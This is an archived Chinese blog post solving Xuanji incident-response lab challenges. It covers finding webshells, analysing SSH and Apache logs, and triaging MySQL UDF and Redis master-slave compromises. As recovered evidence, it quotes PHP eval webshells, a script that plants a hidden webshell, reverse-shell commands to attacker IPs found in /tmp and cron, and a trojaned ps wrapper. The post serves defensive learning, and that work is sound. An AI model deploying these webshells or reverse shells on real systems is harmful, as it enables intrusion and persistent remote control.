---
title: 玄机应急响应汇总
author: sunempty
blog_name: sunempty
blog_url: https://sun1028.top/
source_url: https://sun1028.top/2026/01/30/%E7%8E%84%E6%9C%BA%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94%E6%B1%87%E6%80%BB
published_at: '2026-01-30'
archived_at: '2026-12-29'
category: 07-blueteam-defense
tags:
- Web
- Java
- CTF
- 学习笔记
- sunempty
- 应急响应
summary: 说到前面 原来打的零零星星的，想着放假抽一天来再打一遍，有些流程可能没那么详细，还请谅解 本篇仅是本人对应急响 […]
license: 版权归原作者所有
content_hash: sha256:a0a1a3e3ebe723f6692930580346c5b20a07fb5f60cea594940193e21bb31c5f
---

> **原文标题**：玄机应急响应汇总
> **作者 / 博客**：sunempty（[sunempty](https://sun1028.top/)）
> **原文链接**：<https://sun1028.top/2026/01/30/%E7%8E%84%E6%9C%BA%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94%E6%B1%87%E6%80%BB>
> **发布日期**：2026-01-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 说到前面

原来打的零零星星的，想着放假抽一天来再打一遍，有些流程可能没那么详细，还请谅解

本篇仅是本人对应急响应的学习记录，具体做题步骤可能有跳，可能没有很具体的答疑和写出知识点

# 第一章 应急响应-webshell查杀

简介

```
靶机账号密码 root xjwebshell
1.黑客webshell里面的flag flag{xxxxx-xxxx-xxxx-xxxx-xxxx}
2.黑客使用的什么工具的shell github地址的md5 flag{md5}
3.黑客隐藏shell的完整路径的md5 flag{md5} 注 : /xxx/xxx/xxx/xxx/xxx.xxx
4.黑客免杀马完整路径 md5 flag{md5}
```

# Q1&Q2

1.黑客webshell里面的flag flag{xxxxx-xxxx-xxxx-xxxx-xxxx}

2.黑客使用的什么工具的shell github地址的md5 flag{md5}

进去一顿找其实也能找到

可以在findshell中直接下载，也可以使用命令

```
tar -czvf html.tar.gz ./
```

可以直接放D盾里直接扫

也可以手动查找

```
/var/www/html/include/gz.php
```

```
flag{027ccd04-5065-48b6-a32d-77c704a5e26d}
```

使用什么shell工具

```
$data=encode($data,$key);
     if (isset($_SESSION[$payloadName])){
         $payload=encode($_SESSION[$payloadName],$key);
         if (strpos($payload,"getBasicsInfo")===false){
             $payload=encode($payload,$key);
```

是哥斯拉

```
https://github.com/BeichenDream/Godzilla
```

md5一下

```
 flag{39392de3218c333f794befef07ac9257}
```

# Q3&Q4

3.黑客隐藏shell的完整路径的md5 flag{md5} 注 : /xxx/xxx/xxx/xxx/xxx.xxx 4.黑客免杀马完整路径 md5 flag{md5}

隐藏shell的完整路径

```
/var/www/html/include/Db/.Mysqli.php
```

使用`ls -a`查看隐藏文件

```
在 Linux / macOS / Unix 中：
以“.”开头的文件会被默认视为隐藏文件（也叫“点文件”）。
例如：.bashrc、.gitignore、.env

查看隐藏文件的命令：
ls -a：列出当前目录下的所有文件（包括隐藏的）。

创建隐藏文件：
touch .myhiddenfile
```

md5一下

```
 flag{aebac0e58cd6c5fad1695ee4d1ac1919}
```

免杀马

```
简单来说：免杀马是指经过处理，能在一段特殊时间内绕过大部分杀毒软件检测的木马程序
```

丢杀毒软件看一下，有一个没有扫出来

```
/var/www/html/wap/top.php
```

md5一下之后就是

```
 flag{eeff2eabfd9b7a6d26fc1a53d3f7d1de}
```

# 第一章 应急响应-Linux日志分析

Linux下常见的日志目录：

- `/var/log/syslog`：记录系统的通用日志信息，适用于大多数Linux发行版
- `/var/log/messages`：记录系统的通用日志信息，通常在Red Hat系的发行版中使用
- `/var/log/auth.log`：记录身份验证相关的日志信息，如登录尝试、sudo命令使用等
- `/var/log/kern.log`：记录内核相关的日志信息
- `/var/log/dmesg`：记录系统启动时的内核消息
- `/var/log/boot.log`：记录系统启动过程中的消息
- `/var/log/cron.log`：记录定时任务相关的日志信息
- `/var/log/mail.log`：记录邮件系统相关的日志信息
- `/var/log/apache2/access.log`和`/var/log/apache2/error.log`：记录Apache服务器的访问日志和错误日志
- `/var/log/nginx/access.log`和`/var/log/nginx/error.log`：记录Nginx服务器的访问日志和错误日志

其中常用的就是auth.log

`auth.log`中记录的典型事件包括：

| 事件类型 | 示例 |
| --- | --- |
| 用户登录/退出 | SSH 登录、控制台登录等 |
| `sudo` 命令使用 | 谁使用了 `sudo`、是否成功 |
| SSH 登录尝试 | 成功/失败，来源 IP |
| PAM 身份验证 | Pluggable Authentication Module |
| 系统服务认证 | 如 cron、polkit、GDM、LightDM |
| 密码错误或账户锁定 |  |

简介

```
 账号root密码linuxrz
 ssh root@IP
 1.有多少IP在爆破主机ssh的root帐号，如果有多个使用","分割
 2.ssh爆破成功登陆的IP是多少，如果有多个使用","分割
 3.爆破用户名字典是什么？如果有多个使用","分割
 4.登陆成功的IP共爆破了多少次
 5.黑客登陆主机后新建了一个后门用户，用户名是多少
```

# Q1&Q2

1.有多少IP在爆破主机ssh的root帐号，如果有多个使用”,”分割

2.ssh爆破成功登陆的IP是多少，如果有多个使用”,”分割

```
cat auth.log.1|grep -a "Failed password for root"
```

```
root@ip-10-0-10-1:/var/log# cat auth.log.1|grep -a "Failed password for root"
Aug  1 07:42:32 linux-rz sshd[7471]: Failed password for root from 192.168.200.32 port 51888 ssh2
Aug  1 07:47:13 linux-rz sshd[7497]: Failed password for root from 192.168.200.2 port 34703 ssh2
Aug  1 07:47:18 linux-rz sshd[7499]: Failed password for root from 192.168.200.2 port 46671 ssh2
Aug  1 07:47:20 linux-rz sshd[7501]: Failed password for root from 192.168.200.2 port 39967 ssh2
Aug  1 07:47:22 linux-rz sshd[7503]: Failed password for root from 192.168.200.2 port 46647 ssh2
Aug  1 07:52:59 linux-rz sshd[7606]: Failed password for root from 192.168.200.31 port 40364 ssh2
root@ip-10-0-10-1:/var/log# cat auth.log.1 | grep -a "Failed password for root" | awk '{print $11}' | sort | uniq -c | sort -nr | more
      4 192.168.200.2
      1 192.168.200.32
      1 192.168.200.31
```

看到三个ip就是

```
flag{192.168.200.2,192.168.200.31,192.168.200.32}
```

找成功登陆的ip

```
root@ip-10-0-10-1:/var/log# cat auth.log.1|grep -a "Accepted "
Aug  1 07:47:23 linux-rz sshd[7505]: Accepted password for root from 192.168.200.2 port 46563 ssh2
Aug  1 07:50:37 linux-rz sshd[7539]: Accepted password for root from 192.168.200.2 port 48070 ssh2
```

```
flag{192.168.200.2}
```

# Q3&Q4

3.爆破用户名字典是什么？如果有多个使用”,”分割

4.登陆成功的IP共爆破了多少次

使用字典

```
root@ip-10-0-10-1:/var/log# cat auth.log.1|grep -a "Failed password"| grep -o 'for .* from'|uniq -c|sort -nr
      5 for invalid user user from
      5 for invalid user hello from
      5 for invalid user  from
      4 for root from
      1 for root from
      1 for root from
      1 for invalid user test3 from
      1 for invalid user test2 from
      1 for invalid user test1 from
```

```
flag{user,hello,root,test3,test2,test1}
```

爆破了多少次

```
cat auth.log.1|grep -a "192.168.200.2"|grep "for root"
```

```
flag{4}
```

# Q5

5.黑客登陆主机后新建了一个后门用户，用户名是多少

可以直接查看`/etc/passwd`

**用户账号信息文件之一**，它记录了系统中每个用户的基本信息

格式说明：

```
用户名:密码占位符:用户ID:组ID:备注信息:主目录:默认Shell
```

| 字段序号 | 含义 |
| --- | --- |
| 1. 用户名 | 系统登录名（如 `root`、`john`） |
| 2. 密码占位符 | 通常是 `x`，表示密码存储在 `/etc/shadow` |
| 3. 用户 ID（UID） | 0 表示 root 用户，其他普通用户通常从 1000+ 开始 |
| 4. 组 ID（GID） | 对应的主组 ID |
| 5. 用户信息 | 一些备注（如真实姓名，可为空） |
| 6. 主目录 | 用户登录后的家目录路径 |
| 7. 默认 shell | 登录后使用的 Shell，如 `/bin/bash`、`/usr/sbin/nologin` |

也可以

```
cat auth.log.1|grep -a "new user"
```

```
flag{test2}
```

# 第一章 应急响应- Linux入侵排查

简介

```
账号：root 密码：linuxruqin
ssh root@IP
1.web目录存在木马，请找到木马的密码提交
2.服务器疑似存在不死马，请找到不死马的密码提交
3.不死马是通过哪个文件生成的，请提交文件名
4.黑客留下了木马文件，请找出黑客的服务器ip提交
5.黑客留下了木马文件，请找出黑客服务器开启的监端口提交
```

# Q1&Q2&Q3

1.web目录存在木马，请找到木马的密码提交

2.服务器疑似存在不死马，请找到不死马的密码提交

3.不死马是通过哪个文件生成的，请提交文件名

1.php当中

```
<?php eval($_POST[1]);?>
```

密码是1，对应

```
flag{1}
```

不死马

index.php中有

```
$file = '/var/www/html/.shell.php';
$code = '<?php if(md5($_POST["pass"])=="5d41402abc4b2a76b9719d911017c592"){@eval($_POST[cmd]);}?>';
file_put_contents($file, $code);
```

但是没有不死马的循环特征，一会跟进

密码是有的了，解密一下md5

```
flag{hello}
```

找到生成不死马的文件

```
<?php
include('config.php');
include(SYS_ROOT.INC.'common.php');
$path=$_SERVER['PATH_INFO'].($_SERVER['QUERY_STRING']?'?'.str_replace('?','',$_SERVER['QUERY_STRING']):'');
if(substr($path, 0,1)=='/'){
	$path=substr($path,1);
}
$path = Base::safeword($path);
$ctrl=isset($_GET['action'])?$_GET['action']:'run';
if(isset($_GET['createprocess']))
{
	Index::createhtml(isset($_GET['id'])?$_GET['id']:0,$_GET['cat'],$_GET['single']);
}else{
	Index::run($path);
}
$file = '/var/www/html/.shell.php';
$code = '<?php if(md5($_POST["pass"])=="5d41402abc4b2a76b9719d911017c592"){@eval($_POST[cmd]);}?>';
file_put_contents($file, $code);
system('touch -m -d "2021-01-01 00:00:01" .shell.php');
usleep(3000);
?>
```

```
flag{index.php}
```

# Q4&Q5

4.黑客留下了木马文件，请找出黑客的服务器ip提交

5.黑客留下了木马文件，请找出黑客服务器开启的监端口提交

丢进微步沙箱

![](./images/01.webp)

```
flag{10.11.55.21}
```

对应端口看沙箱的流量包

![](./images/02.webp)

```
flag{3333}
```

或者是把文件下载下来之后，利用chmod命令修改成运行权限

```
chmod +x shell.elf
./shell.elf
查看网络连接
netstat -antlp
```

注：记得练习Linux命令

# 第二章 日志分析-apache日志分析

```
简介
账号密码 root apacherizhi
ssh root@IP
1、提交当天访问次数最多的IP，即黑客IP：
2、黑客使用的浏览器指纹是什么，提交指纹的md5：
3、查看包含index.php页面被访问的次数，提交次数：
4、查看黑客IP访问了多少次，提交次数：
5、查看2023年8月03日8时这一个小时内有多少IP访问，提交次数:
```

apache日志分析

# Q1

1、提交当天访问次数最多的IP，即黑客IP

查看访问次数最多的ip

查看日志文件，`/var/log/apache2`下

通过命令,apache日志中通常每行第一个字段就是ip地址，所以使用awk直接从第一个字段进行提取

```
cat access.log.1 | awk '{print $1}' | sort |uniq -c | sort -nr
```

得到

```
root@ip-10-0-10-3:/var/log/apache2# cat access.log.1 | awk '{print $1}' | sort |uniq -c | sort -nr
   6555 192.168.200.2
     29 ::1
      5 192.168.200.38
      1 192.168.200.48
      1 192.168.200.211
      1
```

flag

```
flag{192.168.200.2}
```

# Q2

2、黑客使用的浏览器指纹是什么，提交指纹的md5

从日志中查询，利用grep锁定ip

```
root@ip-10-0-10-3:/var/log/apache2# cat access.log.1 | grep 192.168.200.2 | awk -F'"' '{print $6}' access.log.1 | sort |uniq -c | sort -nr
   6543 Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36
     29 Apache/2.4.38 (Debian) (internal dummy connection)
     12 Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/115.0
      5 curl/7.29.0
      1 curl/7.74.0
      1 curl/7.68.0
      1
```

指纹

```
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36
```

md5后

```
flag{2d6330f380f44ac20f3a02eed0958f66}
```

# Q3

3、查看包含index.php页面被访问的次数，提交次数

一步到位

```
 grep -c "/index.php" access.log.1
```

flag

```
flag{27}
```

# Q4

4、查看黑客IP访问了多少次，提交次数

```
root@ip-10-0-10-3:/var/log/apache2# cat access.log.1 | awk '{print $1}' | sort |uniq -c | sort -nr
   6555 192.168.200.2
     29 ::1
      5 192.168.200.38
      1 192.168.200.48
      1 192.168.200.211
      1
```

flag

```
flag{6555}
```

# Q5

5、查看2023年8月03日8时这一个小时内有多少IP访问，提交次数

```
root@ip-10-0-10-3:/var/log/apache2# grep "03/Aug/2023:08:" access.log.1 | awk '{print $1}' | sort | uniq -c | sort -nr
   6555 192.168.200.2
     29 ::1
      5 192.168.200.38
      1 192.168.200.48
      1 192.168.200.211
```

看到有五个ip访问

```
flag{5}
```

# 第二章日志分析-mysql应急响应

```
简介
mysql应急响应 ssh账号 root  密码 xjmysql
ssh env.xj.edisec.net  -p xxxxx
1.黑客第一次写入的shell flag{关键字符串}
2.黑客反弹shell的ip flag{ip}
3.黑客提权文件的完整路径 md5 flag{md5} 注 /xxx/xxx/xxx/xxx/xxx.xx
4.黑客获取的权限 flag{whoami后的值}
```

# Q1

黑客第一次写入的shell flag{关键字符串}

```
root@xuanji:~# cd /var/www/html
root@xuanji:/var/www/html# ls
Writenote.php  adminer.php  common.php  css  images  index.php  js  log.php  search.php  sh.php  tmpubzil.php  tmputsrv.php  tmpuvdzm.php
root@xuanji:/var/www/html# cat sh.php
1       2       <?php @eval($_POST['a']);?>     4
//ccfda79e-7aa1-4275-bc26-a6189eb9a20b
```

flag

```
flag{ccfda79e-7aa1-4275-bc26-a6189eb9a20b}
```

# Q2

黑客反弹shell的ip flag{ip}

查看日志sh.php访问次数和时间，没啥用

```
root@xuanji:/var/log# ls
alternatives.log  apache2  apt  bootstrap.log  btmp  dmesg  dpkg.log  faillog  fsck  lastlog  mysql  mysql.err  mysql.log  supervisor  ubuntu-advantage.log  upstart  wtmp
root@xuanji:/var/log# cd mysql
root@xuanji:/var/log/mysql# ls
error.log
root@xuanji:/var/log/mysql# cat error.log
230731  8:26:51 [Note] Plugin 'InnoDB' is disabled.
230731  8:26:51 [Note] Plugin 'FEEDBACK' is disabled.
230731  8:26:51 [Note] Plugin 'InnoDB' is disabled.
···········································

/tmp/1.sh: line 1: --2023-08-01: command not found
/tmp/1.sh: line 2: Connecting: command not found
/tmp/1.sh: line 3: HTTP: command not found
/tmp/1.sh: line 4: Length:: command not found
/tmp/1.sh: line 5: Saving: command not found
/tmp/1.sh: line 7: 0K: command not found
/tmp/1.sh: line 9: syntax error near unexpected token `('
/tmp/1.sh: line 9: `2023-08-01 02:16:35 (5.01 MB/s) - '1.sh' saved [43/43]'
260128 07:11:04 mysqld_safe Starting mysqld daemon with databases from /var/lib/mysql
260128  7:11:04 [Note] /usr/sbin/mysqld (mysqld 5.5.64-MariaDB-1ubuntu0.14.04.1) starting as process 363 ...
260128  7:11:04 InnoDB: The InnoDB memory heap is disabled
260128  7:11:04 InnoDB: Mutexes and rw_locks use GCC atomic builtins
260128  7:11:04 InnoDB: Compressed tables use zlib 1.2.8
260128  7:11:04 InnoDB: Using Linux native AIO
260128  7:11:04 InnoDB: Initializing buffer pool, size = 128.0M
260128  7:11:04 InnoDB: Completed initialization of buffer pool
260128  7:11:04 InnoDB: highest supported file format is Barracuda.
InnoDB: The log sequence number in ibdata files does not match
InnoDB: the log sequence number in the ib_logfiles!
InnoDB: Restoring possible half-written data pages from the doublewrite buffer...
260128  7:11:04  InnoDB: Waiting for the background threads to start
260128  7:11:05 Percona XtraDB (http://www.percona.com) 5.5.61-MariaDB-38.13 started; log sequence number 3046162
260128  7:11:05 [Note] Plugin 'FEEDBACK' is disabled.
260128  7:11:05 [Note] Server socket created on IP: '127.0.0.1'.
260128  7:11:05 [ERROR] mysqld: Table './mysql/func' is marked as crashed and should be repaired
260128  7:11:05 [Warning] Checking table:   './mysql/func'
260128  7:11:05 [ERROR] mysql.func: 1 client is using or hasn't closed the table properly
260128  7:11:05 [Note] Event Scheduler: Loaded 0 events
260128  7:11:05 [Note] /usr/sbin/mysqld: ready for connections.
Version: '5.5.64-MariaDB-1ubuntu0.14.04.1'  socket: '/var/run/mysqld/mysqld.sock'  port: 3306  (Ubuntu)
root@xuanji:/var/log/mysql# cd /tmp
root@xuanji:/tmp# ls
1.sh                                    apache2-stdout---supervisor-_bJEJ_.log  mysql-stdout---supervisor-jqPzCf.log  ssh-stdout---supervisor-E1AYpO.log
apache2-stderr---supervisor-2CGCPX.log  mysql-stderr---supervisor-lFq38k.log    ssh-stderr---supervisor-p4XcNP.log    supervisor.sock
root@xuanji:/tmp# cat 1.sh
bash -i >&/dev/tcp/192.168.100.13/777 0>&1root@xuanji:/tmp#
```

flag

```
flag{192.168.100.13}
```

# Q3

黑客提权文件的完整路径 md5 flag{md5} 注 /xxx/xxx/xxx/xxx/xxx.xx

Mysql的提权方式判断

UDF提权，启动项提权，CVE还有MOF提权

首先查看靶机mysql版本

```
root@xuanji:~# mysql -V
mysql  Ver 15.1 Distrib 5.5.64-MariaDB, for debian-linux-gnu (x86_64) using readline 5.2
```

UDF提权，所以目标放在UDF动态链接库上

UDF 的动态链接库文件放置于 /usr/lib/mysql/plugin/ 或 /usr/lib64/mysql/plugin

```
root@xuanji:~# cd /usr
root@xuanji:/usr# ls
bin  games  include  lib  local  sbin  share  src
root@xuanji:/usr# cd /lib/mysql
-bash: cd: /lib/mysql: No such file or directory
root@xuanji:/usr# ls
bin  games  include  lib  local  sbin  share  src
root@xuanji:/usr# cd bin
root@xuanji:/usr/bin# cd ../
root@xuanji:/usr# cd lib
root@xuanji:/usr/lib# cd mysql
root@xuanji:/usr/lib/mysql# cd plugin
root@xuanji:/usr/lib/mysql/plugin# ls
auth_pam.so  auth_socket.so  dialog.so  ha_innodb.so  handlersocket.so  mysql_clear_password.so  mysqludf.so  semisync_master.so  semisync_slave.so  server_audit.so  sphinx.so  sql_errlog.so  udf.so
root@xuanji:/usr/lib/mysql/plugin# ls -al
total 4752
drwxr-xr-x. 1 mysql mysql      39 Aug  1  2023 .
drwxr-xr-x. 1 root  root       20 Jul 31  2023 ..
-rw-r--r--. 1 mysql mysql   10416 May 16  2019 auth_pam.so
-rw-r--r--. 1 mysql mysql    6464 May 16  2019 auth_socket.so
-rw-r--r--. 1 mysql mysql   10200 May 16  2019 dialog.so
-rw-r--r--. 1 mysql mysql 1600136 May 16  2019 ha_innodb.so
-rw-r--r--. 1 mysql mysql  159304 May 16  2019 handlersocket.so
-rw-r--r--. 1 mysql mysql    6104 May 16  2019 mysql_clear_password.so
-rw-rw-rw-. 1 mysql mysql   10754 Aug  1  2023 mysqludf.so
-rw-r--r--. 1 mysql mysql   39944 May 16  2019 semisync_master.so
-rw-r--r--. 1 mysql mysql   14736 May 16  2019 semisync_slave.so
-rw-r--r--. 1 mysql mysql   55696 May 16  2019 server_audit.so
-rw-r--r--. 1 mysql mysql 2918008 May 16  2019 sphinx.so
-rw-r--r--. 1 mysql mysql   11008 May 16  2019 sql_errlog.so
-rw-rw-rw-. 1 mysql mysql      34 Aug  1  2023 udf.so
root@xuanji:/usr/lib/mysql/plugin# cat udf.so
1       2       <?php @eval($_POST['a']);?>
```

所以提权文件完整路径为

```
/usr/lib/mysql/plugin/udf.so
```

md5

```
flag{B1818BDE4E310F3D23F1005185B973E7}
```

# Q4

黑客获取的权限 flag{whoami后的值}

黑客提权通过mysql提权，在comment.php中泄露了数据库连接信息

```
root@xuanji:/var/www/html# cat common.php
<?php
$conn=mysqli_connect("localhost","root","334cc35b3c704593","cms","3306");
if(!$conn){
echo "数据库连接失败";
}
root@xuanji:/var/www/html# Connection to env.xj.edisec.net closed by remote host.
Connection to env.xj.edisec.net closed.
```

黑客通过udf上传so文件进行提权的，通过自定义函数，所以我们可以直接通过查询mysql有哪些函数进行锁定

```
select * from mysql.func;
```

同样在日志中也可以找到执行了什么命令

```
root@xuanji:~# mysql -u root -p
Enter password:
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 1
Server version: 5.5.64-MariaDB-1ubuntu0.14.04.1 (Ubuntu)

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| cms                |
| mysql              |
| performance_schema |
+--------------------+
4 rows in set (0.00 sec)

MariaDB [(none)]> select * mysql.fun
    -> ;
ERROR 1064 (42000): You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near 'mysql.fun' at line 1
MariaDB [(none)]> ;
ERROR: No query specified

MariaDB [(none)]>
MariaDB [(none)]>
MariaDB [(none)]> select * from mysql.func;
+----------+-----+-------------+----------+
| name     | ret | dl          | type     |
+----------+-----+-------------+----------+
| sys_eval |   0 | mysqludf.so | function |
+----------+-----+-------------+----------+
1 row in set (0.00 sec)

MariaDB [(none)]> select sys_eval();
ERROR 1123 (HY000): Can't initialize function 'sys_eval'; Expected exactly one string type parameter
MariaDB [(none)]> select sys_eval("whoami");
+--------------------+
| sys_eval("whoami") |
+--------------------+
| mysql
             |
+--------------------+
1 row in set (0.01 sec)
```

```
flag{mysql}
```

# 第二章日志分析-redis应急响应

```
服务器场景操作系统 Linux
服务器账号密码 root xjredis

任务环境说明
    注：样本请勿在本地运行！！！样本请勿在本地运行！！！样本请勿在本地运行！！！
    应急响应工程师小王某人收到安全设备告警服务器被植入恶意文件，请上机排查
```

# Q1&Q3

通过本地 PC SSH到服务器并且分析黑客攻击成功的 IP 为多少,将黑客 IP 作为 FLAG 提交

通过本地 PC SSH到服务器并且分析黑客反弹 shell 的IP 为多少,将反弹 shell 的IP 作为 FLAG 提交

redis.log：记录了 Redis 服务器的运行状态、事件和操作

```
cat /var/log/redis.log
```

提取一下IP

```
cat /var/log/redis.log | grep -oE '[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+' | sort | uniq -c | sort -nr
```

主从复制攻击

对于redis主从复制攻击, 攻击者需要将攻击机设为主机, 被攻击的redis设为从机 利用redis主从复制的功能通过 FULLRESYNC 将主机上的文件同步复制至从机上 然后再利用redis4.x/5.x的指令可以通过外部加载的特性, 加载恶意so文件从而实现利用redis完成提权从而执行系统命令

```
# 从日志中提取的IP
192.168.200.2     # 攻击者控制Redis的客户端IP
192.168.100.13    # 攻击者尝试设置的恶意主服务器（端口8888）
192.168.31.55     # 攻击者尝试设置的另一个恶意主服务器
192.168.100.20    # 攻击成功的恶意主服务器
```

主服务器的切换

日志显示了几次主服务器地址的更改，从 192.168.100.13:8888 切换到 192.168.31.55:8888，然后再次切换到 192.168.100.20:8888

关键加载模块`Module 'system' loaded from ./exp.so`

192.168.100.13尝试进行攻击失败，192.168.100.20判定为成功（可疑）

```
flag{192.168.100.20}
```

通过查看系统日志/var/log/syslog.，此日志会包含**系统服务日志：系统启动/关闭、服务状态变化、硬件检测；认证和安全日志：SSH登录尝试（成功/失败）、用户认证、sudo命令执行、su切换用户；进程和内核日志：进程异常终止、内核消息、系统错误；定时任务日志：cron任务执行、at任务执行；应用程序日志：各种服务的日志（如果配置了syslog）**

在日志中发现

```
root@ip-10-0-10-1:~# cat /var/log/syslog.1
Aug  1 00:00:12 redis-yingji rsyslogd:  [origin software="rsyslogd" swVersion="8.1901.0" x-pid="423" x-info="https://www.rsyslog.com"] rsyslogd was HUPed
Aug  1 00:00:12 redis-yingji systemd[1]: logrotate.service: Succeeded.
Aug  1 00:00:12 redis-yingji systemd[1]: Started Rotate log files.
Aug  1 00:01:01 redis-yingji CRON[2944]: (root) CMD (/bin/sh -i >& /dev/tcp/192.168.100.20/7777 0>&1)
Aug  1 00:01:01 redis-yingji CRON[2943]: (CRON) info (No MTA installed, discarding output)
Aug  1 00:02:01 redis-yingji CRON[2946]: (root) CMD (/bin/sh -i >& /dev/tcp/192.168.100.20/7777 0>&1)
Aug  1 00:02:01 redis-yingji CRON[2945]: (CRON) info (No MTA installed, discarding output)
Aug  1 00:03:01 redis-yingji CRON[2948]: (root) CMD (/bin/sh -i >& /dev/tcp/192.168.100.20/7777 0>&1)
Aug  1 00:03:01 redis-yingji CRON[2947]: (CRON) info (No MTA installed, discarding output)
························
```

计划任务，反弹的ip为192.158.100.20

然后查看计划任务

```
root@ip-10-0-10-1:~# crontab -l
# Edit this file to introduce tasks to be run by cron.
#
# Each task to run has to be defined through a single line
# indicating with different fields when the task will be run
# and what command to run for the task
#
# To define the time you can provide concrete values for
# minute (m), hour (h), day of month (dom), month (mon),
# and day of week (dow) or use '*' in these fields (for 'any').
#
# Notice that tasks will be started based on the cron's system
# daemon's notion of time and timezones.
#
# Output of the crontab jobs (including errors) is sent through
# email to the user the crontab file belongs to (unless redirected).
#
# For example, you can run a backup of all your user accounts
# at 5 a.m every week with:
# 0 5 * * 1 tar -zcf /var/backups/home.tgz /home/
#
# For more information see the manual pages of crontab(5) and cron(8)
#
*/1 * * * *  /bin/sh -i >& /dev/tcp/192.168.100.13/7777 0>&1
# m h  dom mon dow   command
```

哎，怎么对不上，可以看到反弹shell的ip为

```
flag{192.158.100.20,192.168.100.13}
但是提交
flag{192.168.100.13}才行
```

# Q2

通过本地 PC SSH到服务器并且分析黑客第一次上传的恶意文件,将黑客上传的恶意文件里面的 FLAG 提交

我们前面看到了黑客加载了exp.so文件

```
find / -name "exp.so"
```

查看即送flag

```
flag{XJ_78f012d7-42fc-49a8-8a8c-e74c87ea109b}
```

# Q4

通过本地 PC SSH到服务器并且溯源分析黑客的用户名，并且找到黑客使用的工具里的关键字符串(flag{黑客的用户-关键字符串} 注关键字符串 xxx-xxx-xxx)。将用户名和关键字符串作为 FLAG提交

对应的是redis写公钥，所以在.ssh目录会存放keys

```
root@ip-10-0-10-1:~# cd .ssh
root@ip-10-0-10-1:~/.ssh# ls
authorized_keys
root@ip-10-0-10-1:~/.ssh# cat  authorized_keys
REDIS0009�      redis-ver5.0.1�
�edis-bits�@�ctime�tO�dused-mem�XU
 aof-preamble���xxsshB9

ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDDh4OEFvyb4ubM7YPvzG/FfO6jE4PjLdmuCUdGP+aeLeJB5SXYT6zHkU9wlfY/Fo4UuBlhTqBaS6Ih/Wf62KepzrMsTQQYcSG/Xp8lgFzVCCFAk7apzxfRCPNk1pxaGiEF6MPoCmUu1UhC3ta3xyh2c4KZls0hyFN9JZsuD+siT8KVqm856vQ+RaTrZi3ThMa5gbeH+v3ZUcO35ZfMKor/uWXffHT0Yi06dsgIMN3faIiBrd1Lg0B5kOTaDq3fHs8Qs7pvR9C4ZTm2AK/Oct8ULdsnfS2YWtrYyC8rzNip9Wf083ZY1B4bj1UoxD+QwgThh5VP3xgRd9KDSzEYIBabstGh8GU5zDxr0zIuhQM35I0aALvojXl4QaaEnZwpqU3ZkojPG2aNC0QdiBK7eKwA38Gk+V8DEWc/TTkO+wm3aXYdll5sPmoWTAonaln1nmCiTDn4jKb73DxYHfSgNIDpJ6fS5kbWL5UJnElWCrxzaXKHUlqXJj3x81Oz6baFNv8= xj-test-user
```

谷歌一下`xj-test-user`

![](./images/03.webp)

```
flag{xj-test-user-wow-you-find-flag}
```

# Q5

通过本地 PC SSH到服务器并且分析黑客篡改的命令,将黑客篡改的命令里面的关键字符串作为 FLAG 提交

一键查看系统命令完整性

```
ls -la /bin/bash /bin/sh /usr/bin/whoami /usr/bin/id /usr/bin/ps /usr/bin/netstat /usr/bin/ss
```

```
# ls -la /bin/bash /bin/sh /usr/bin/whoami /usr/bin/id /usr/bin/ps /usr/bin/netstat /usr/bin/ss
-rwxr-xr-x 1 root root 1168776 Apr 18  2019 /bin/bash
lrwxrwxrwx 1 root root       4 Nov 18  2022 /bin/sh -> dash
-rwxr-xr-x 1 root root   43808 Feb 28  2019 /usr/bin/id
-rwxr-xr-x 1 root root  155096 Sep 24  2018 /usr/bin/netstat
-rwxrwxrwx 1 root root     178 Jul 31  2023 /usr/bin/ps
-rwxr-xr-x 1 root root  161488 Dec  3  2020 /usr/bin/ss
-rwxr-xr-x 1 root root   35456 Feb 28  2019 /usr/bin/whoami
```

可以看到ps的权限异常，ps的权限不应该是-rwxrwxrwx, 而应该是-rwxr-xr-x

```
root@ip-10-0-10-1:~/.ssh# cd
root@ip-10-0-10-1:~# cat /usr/bin/ps
#/bin/bash
oldifs="$IFS"
IFS='\$n'
result=$(ps_ $1 $2 $3|grep -v 'threadd' )
for v in $result;
do
        echo -e "$v\t";
done
IFS="$oldifs"
#//c195i2923381905517d818e313792d196
```

```
flag{c195i2923381905517d818e313792d196}
```

# 第三章 权限维持-linux权限维持-隐藏

```
简介
1.黑客隐藏的隐藏的文件 完整路径md5
2.黑客隐藏的文件反弹shell的ip+端口 {ip:port}
3.黑客提权所用的命令 完整路径的md5 flag{md5}
4.黑客尝试注入恶意代码的工具完整路径md5
5.使用命令运行 ./x.xx 执行该文件  将查询的 Exec****** 值 作为flag提交 flag{/xxx/xxx/xxx}
```

# Q1&Q2

黑客隐藏的隐藏的文件 完整路径md5

隐藏文件想到`libprocesshider` ，它是一个进程隐藏工具，常用于黑客攻击中隐藏恶意进程

通常在`/tmp`下

```
root@xuanji:~# cd /tmp
root@xuanji:/tmp# ls
1.sh                                    apache2-stdout---supervisor-TuEqON.log  mysql-stdout---supervisor-mjjTXg.log  ssh-stdout---supervisor-fotO0f.log
apache2-stderr---supervisor-07IDMt.log  mysql-stderr---supervisor-bUYk83.log    ssh-stderr---supervisor-0NKf1k.log    supervisor.sock
root@xuanji:/tmp# ls  -al
total 32
drwxrwxrwt. 1 root  root  16384 Jan 28 09:23 .
drwxr-xr-x. 1 root  root     85 Jan 28 09:23 ..
drwxr-xr-x. 3 root  root     29 Aug  3  2023 .temp
